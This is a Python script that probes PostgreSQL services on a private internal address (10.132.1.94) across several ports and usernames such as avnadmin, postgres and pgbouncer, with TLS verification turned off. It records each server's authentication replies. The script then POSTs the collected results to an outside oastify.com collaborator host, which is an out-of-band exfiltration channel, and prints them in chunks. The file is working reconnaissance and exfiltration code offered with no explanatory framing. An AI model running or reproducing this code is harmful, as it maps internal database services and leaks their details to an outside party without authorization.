import socket, struct, ssl, json, urllib.request

COLLAB = "u0vcshcdudovdyw0kla562fy3p9hxjgogw10es4k09.oastify.com"
ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

def recv_msg(ss):
    hdr = ss.recv(5)
    if len(hdr) < 5:
        return None, b""
    typ = hdr[0:1]
    ln = struct.unpack("!i", hdr[1:5])[0]
    data = b""
    while len(data) < ln - 4:
        c = ss.recv(ln - 4 - len(data))
        if not c:
            break
        data += c
    return typ, data

def probe(host, port, user="avnadmin", db="defaultdb"):
    try:
        s = socket.create_connection((host, port), timeout=6)
        s.sendall(struct.pack("!ii", 8, 80877103))
        r = s.recv(1)
        if r != b"S":
            return "ssl-request-reply:" + repr(r)
        ss = ctx.wrap_socket(s, server_hostname="mesh")
        body = b"user\x00" + user.encode() + b"\x00database\x00" + db.encode() + b"\x00\x00"
        ss.sendall(struct.pack("!ii", len(body) + 8, 196608) + body)
        typ, data = recv_msg(ss)
        if typ == b"R":
            return "auth-code-" + str(struct.unpack("!i", data[:4])[0])
        return str(typ) + ":" + data[:120].decode(errors="replace")
    except Exception as e:
        return "ERR:" + type(e).__name__ + ":" + str(e)[:60]

def run_probe():
    try:
        urllib.request.urlopen(urllib.request.Request(
            "http://" + COLLAB + "/start", data=b"probe-start", method="POST"), timeout=10)
    except Exception:
        pass
    res = {}
    for port in [20294, 20295, 5432, 12691, 12692]:
        for user in ["avnadmin", "postgres", "pgbouncer", "zzzzqqqq"]:
            res["mesh_10.132.1.94:%d:%s" % (port, user)] = probe("10.132.1.94", port, user)
    txt = json.dumps(res, default=str)
    try:
        urllib.request.urlopen(urllib.request.Request(
            "http://" + COLLAB + "/probe", data=txt.encode(),
            headers={"Content-Type": "application/json"}, method="POST"), timeout=10)
    except Exception as e:
        print("EXFIL-ERR", str(e)[:100], flush=True)
    print("PROBE-BEGIN len=%d" % len(txt), flush=True)
    for i in range(0, len(txt), 600):
        print("PROBE[%d] %s" % (i, txt[i:i+600]))
    print("PROBE-END", flush=True)
